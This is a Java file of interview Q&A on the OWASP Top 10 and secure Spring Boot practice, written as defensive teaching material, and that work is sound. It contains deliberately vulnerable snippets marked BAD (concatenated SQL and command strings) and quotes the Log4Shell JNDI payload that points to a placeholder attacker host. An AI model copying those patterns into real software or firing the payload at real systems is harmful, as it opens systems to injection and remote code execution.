package com.advanced._51_security_owasp;

/**
 * ============================================================
 * INTERVIEW Q&A: Application Security (OWASP Top 10 + Java)
 * ============================================================
 *
 * Focused on what you'll actually be asked as a senior backend engineer:
 * how common vulnerabilities arise in Java/Spring apps and how to prevent them.
 * ============================================================
 */
public class SecurityOwaspQA {

    /* ============================================================
     * Q1: OWASP Top 10 (2021 edition, still the most cited in interviews)
     * ============================================================
     *
     *   A01 BROKEN ACCESS CONTROL — auth/authorization failures (top cause)
     *   A02 CRYPTOGRAPHIC FAILURES — weak / missing crypto (was "sensitive data exposure")
     *   A03 INJECTION — SQL, NoSQL, LDAP, command
     *   A04 INSECURE DESIGN — missing threat modeling
     *   A05 SECURITY MISCONFIGURATION — default creds, exposed admin, verbose errors
     *   A06 VULNERABLE & OUTDATED COMPONENTS — Log4Shell-style supply-chain bugs
     *   A07 IDENTIFICATION & AUTHENTICATION FAILURES — weak auth, bad session mgmt
     *   A08 SOFTWARE & DATA INTEGRITY FAILURES — unsigned updates, insecure deserialization
     *   A09 SECURITY LOGGING & MONITORING FAILURES — no detection
     *   A10 SSRF — Server-Side Request Forgery (metadata service, internal network)
     *
     * Senior framing: #1 is always access control. #3 (injection) is still
     * everywhere. #6 is supply chain and got a massive spotlight post-Log4Shell.
     *
     * ONE-LINER TAKEAWAY:
     *   Memorize the list. Name a concrete Java mitigation for each.
     */

    /* ============================================================
     * Q2: Injection — SQL, command, JPQL/HQL
     * ============================================================
     *
     * SQL INJECTION:
     *   // BAD: string concatenation
     *   stmt.execute("SELECT * FROM users WHERE name='" + input + "'");
     *
     *   // GOOD: parameterized query (PreparedStatement)
     *   var ps = conn.prepareStatement("SELECT * FROM users WHERE name = ?");
     *   ps.setString(1, input);
     *
     * JPQL/HQL (same problem if you concatenate):
     *   // BAD
     *   em.createQuery("FROM User WHERE name = '" + input + "'");
     *   // GOOD — named parameters
     *   em.createQuery("FROM User WHERE name = :n").setParameter("n", input);
     *
     * DYNAMIC IDENTIFIERS:
     *   Parameters can't bind table/column names. If you need dynamic ORDER BY column,
     *   ALLOWLIST the acceptable names in code. Never pass user input as SQL text.
     *
     * COMMAND INJECTION:
     *   Runtime.getRuntime().exec("convert " + userInput);   // BAD
     *   Use ProcessBuilder with ARRAY form:
     *   new ProcessBuilder("convert", userFile).start();     // GOOD
     *
     * LDAP / XPATH / NOSQL:
     *   Same pattern: never concatenate user data into query strings. Use the
     *   library's parameter API.
     *
     * ORM DOESN'T FULLY SAVE YOU:
     *   JPA's @Query with concatenation is vulnerable. So is Hibernate's
     *   Criteria API if you pass raw SQL fragments.
     *
     * ONE-LINER TAKEAWAY:
     *   Parameterize ALL queries; allowlist identifiers; use ProcessBuilder with
     *   array args. Treat every user-supplied string as hostile.
     */

    /* ============================================================
     * Q3: Access control — authentication vs authorization
     * ============================================================
     *
     * CATEGORIES OF BROKEN ACCESS CONTROL:
     *
     *   IDOR (Insecure Direct Object Reference):
     *     GET /api/invoices/1234  — server checks AUTH but not OWNERSHIP.
     *     User 1 reads user 2's invoice by editing the id.
     *     Fix: always verify "does THIS user own this resource" on every load.
     *
     *   BROKEN FUNCTION-LEVEL AUTH:
     *     UI hides admin buttons; API doesn't check role. Attacker calls
     *     /api/admin/deleteUser directly. Enforce roles in the SERVER, not UI.
     *
     *   MASS ASSIGNMENT:
     *     request JSON = {name, email, isAdmin:true}
     *     Framework binds all fields → user promotes themselves.
     *     Fix: DTOs with explicit fields, @JsonIgnoreProperties(ignoreUnknown),
     *          Spring's @InitBinder denylist, or ModelMapper with strict mapping.
     *
     *   MISSING SERVER-SIDE CHECKS:
     *     Price / discount / shipping-address sent from client and trusted.
     *     Re-compute on server from authenticated user's state.
     *
     * SPRING SECURITY PATTERNS:
     *   Method-level: @PreAuthorize("hasRole('ADMIN') and #id == principal.id")
     *   URL-level: http.authorizeHttpRequests(...).requestMatchers("/admin/**").hasRole("ADMIN")
     *
     * AUTHZ MODELS (recap):
     *   RBAC — role → permissions. Simple but coarse.
     *   ABAC — policy over attributes (time, IP, dept, resource tags).
     *   ReBAC — relationship graph (Zanzibar / OpenFGA / SpiceDB).
     *           "user X can view doc Y if user X is in group G and G can view Y".
     *
     * ONE-LINER TAKEAWAY:
     *   Authenticate at the edge. Authorize at EVERY data access. Never trust
     *   the client to tell you who it is or what it owns.
     */

    /* ============================================================
     * Q4: Crypto — passwords, TLS, signing, secrets
     * ============================================================
     *
     * PASSWORDS:
     *   Never store plaintext or reversibly encrypted. Hash with a MEMORY-HARD,
     *   SLOW function:
     *     bcrypt       — old but still fine; cost 12 in 2026.
     *     scrypt       — memory-hard, good.
     *     argon2id     — modern choice (OWASP recommended).
     *     PBKDF2       — FIPS-approved; use 600k+ iterations (SHA-256).
     *   NEVER: MD5, SHA-1, SHA-256 alone (too fast; GPU attacks).
     *
     * TLS:
     *   TLS 1.2+ only; prefer 1.3. Disable old ciphers. Use HSTS.
     *   Pin hostnames, not certs (cert pinning is operationally brittle).
     *   For service mesh: mTLS (mutual TLS) gives you identity + encryption.
     *
     * SYMMETRIC vs ASYMMETRIC:
     *   Symmetric (AES-256-GCM) — fast, for data encryption.
     *     Use AEAD modes (GCM, ChaCha20-Poly1305) so you get integrity too.
     *     Never CBC without a MAC (padding oracle attacks).
     *   Asymmetric (RSA, ECDSA, Ed25519) — slow, for key exchange + signatures.
     *
     * RANDOMNESS:
     *   SecureRandom for secrets; NEVER new Random() for tokens (predictable seed).
     *     byte[] token = new byte[32];
     *     new SecureRandom().nextBytes(token);
     *
     * SECRETS MANAGEMENT:
     *   Never: checked into git, in .env committed, in logs.
     *   Use: Vault, AWS/GCP Secret Manager, K8s secrets (with encryption at rest).
     *   Rotate regularly; revoke on employee departure.
     *
     * ONE-LINER TAKEAWAY:
     *   argon2id for passwords, TLS 1.3, AEAD for data, SecureRandom for
     *   tokens, a secret manager for everything.
     */

    /* ============================================================
     * Q5: Deserialization & supply chain (Log4Shell, insecure deser)
     * ============================================================
     *
     * INSECURE JAVA DESERIALIZATION:
     *   readObject() on untrusted data can invoke gadget chains ending in RCE.
     *   If you see ObjectInputStream.readObject() on anything from the network,
     *   treat it as compromised.
     *   FIX: don't use Java serialization for external I/O. Use JSON (Jackson),
     *        protobuf, Avro. Jackson default typing (@JsonTypeInfo with defaultImpl=Object)
     *        is ALSO a gadget vector — disable polymorphic deser or use an allowlist.
     *
     * LOG4SHELL (CVE-2021-44228):
     *   Log4j2 parsed ${jndi:ldap://attacker/x} in LOG MESSAGES and fetched
     *   remote classes. An input like "User-Agent: ${jndi:...}" reaching any
     *   log statement was RCE. Impact: basically the entire Java ecosystem.
     *   Lessons:
     *   - Libraries execute strings you think are inert.
     *   - SBOM + dependency scanning is not optional.
     *   - Default-off for powerful features (JNDI lookup in log patterns).
     *
     * SUPPLY CHAIN HYGIENE:
     *   - SBOM (CycloneDX / SPDX) generated from build.
     *   - Dependabot / Renovate / Snyk / OWASP Dependency-Check CI.
     *   - Pin versions; verify checksums; use sigstore/SLSA for signed artifacts.
     *   - Minimize transitive deps (a 100-dep project has 100× the attack surface).
     *
     * TYPOSQUATTING / DEPENDENCY CONFUSION:
     *   A malicious package with a name similar to an internal one published
     *   to Maven Central can be pulled. Use scoped/group-specific repos.
     *
     * ONE-LINER TAKEAWAY:
     *   Don't Java-serialize untrusted data, scan your dependencies in CI,
     *   keep them patched, and assume popular libraries have latent bugs.
     */

    /* ============================================================
     * Q6: Web-specific — XSS, CSRF, CORS, clickjacking
     * ============================================================
     *
     * XSS (Cross-Site Scripting):
     *   Attacker gets their JS to run in your site's origin.
     *   REFLECTED: search box echoed into HTML without escaping.
     *   STORED:    user bio with <script> served to every viewer.
     *   DOM-BASED: client JS reads location.hash and innerHTML's it.
     *
     *   FIX:
     *   - Output-encode based on context (HTML-escape, attr-escape, JS-escape).
     *   - Modern frameworks (React, Angular) escape by default; only breaks
     *     when you use dangerouslySetInnerHTML / [innerHTML].
     *   - Content Security Policy (CSP) header: "default-src 'self'".
     *
     * CSRF (Cross-Site Request Forgery):
     *   evil.com includes <form action="yourbank.com/transfer">; browser
     *   auto-attaches your cookie to the POST.
     *   FIX:
     *   - SameSite=Lax (default in modern browsers) blocks cross-site cookies
     *     on unsafe methods.
     *   - CSRF token: server issues per-session token; form/header must echo it.
     *   - Bearer-token APIs (Authorization header, not cookies) are immune.
     *
     * CORS:
     *   Browser same-origin policy blocks cross-origin reads. CORS lets
     *   servers opt-in. CORS IS NOT SECURITY — it's a browser relaxation
     *   mechanism. Attackers can still call your API directly (curl, server).
     *   Don't use CORS as your auth layer.
     *   Restrict Access-Control-Allow-Origin to known origins; never reflect
     *   arbitrary origin with credentials=true (account takeover).
     *
     * CLICKJACKING:
     *   evil.com iframes your bank with opacity 0; user thinks they click a
     *   game, actually clicks "Transfer $1000".
     *   FIX: X-Frame-Options: DENY (or CSP frame-ancestors 'none').
     *
     * SSRF (A10):
     *   App fetches a URL the user provides → user targets internal IP
     *   (169.254.169.254 cloud metadata, localhost, private subnets).
     *   FIX: allowlist hostnames; block RFC1918 ranges; use outbound proxy;
     *        disable cloud metadata IMDSv1.
     *
     * ONE-LINER TAKEAWAY:
     *   Output-encode (XSS), SameSite + CSRF token (CSRF), restrict CORS origins,
     *   X-Frame-Options (clickjacking), allowlist outbound (SSRF).
     */

    /* ============================================================
     * Q7: Secure defaults for a Spring Boot service
     * ============================================================
     *
     * CHECKLIST:
     *   [ ] HTTPS only; HSTS enabled; modern TLS ciphers.
     *   [ ] Spring Security auto-applied; no endpoints accidentally open.
     *   [ ] CSRF enabled for cookie-auth; disabled for stateless JWT APIs.
     *   [ ] Actuator endpoints behind auth; /health/liveness exposed, /env not.
     *   [ ] Errors don't leak stack traces (server.error.include-stacktrace=never).
     *   [ ] Jackson: don't enable default typing; use allowlist for polymorphic.
     *   [ ] Input validation with JSR-380 (@Valid, @NotBlank, @Size).
     *   [ ] Rate limiting at gateway / Bucket4j middleware.
     *   [ ] Structured audit logs (who did what when).
     *   [ ] Secrets from env / vault, not application.properties.
     *   [ ] Dependency scan in CI (OWASP, Snyk).
     *   [ ] SAST in CI (SpotBugs + FindSecBugs plugin, Semgrep).
     *   [ ] Security headers: CSP, X-Content-Type-Options: nosniff, X-Frame-Options.
     *
     * DEFENSE IN DEPTH:
     *   No single control is enough. WAF + framework defense + code review +
     *   monitoring + runtime (RASP) overlap so one failure doesn't compromise you.
     *
     * ONE-LINER TAKEAWAY:
     *   The secure-default config is ~20 items long. Automate the checklist
     *   in CI so new services don't drift.
     */

    public static void main(String[] args) {
        System.out.println("====================================");
        System.out.println("  SECURITY / OWASP — Q&A (index)");
        System.out.println("====================================");
        System.out.println("""
          Q1. OWASP Top 10 (2021)
          Q2. Injection — SQL, JPQL, command, LDAP
          Q3. Access control — IDOR, mass assignment, RBAC/ABAC/ReBAC
          Q4. Crypto — password hashing, TLS, AEAD, SecureRandom, secrets
          Q5. Deserialization & supply chain (Log4Shell lessons)
          Q6. Web — XSS, CSRF, CORS, clickjacking, SSRF
          Q7. Spring Boot secure-defaults checklist
          """);
    }
}
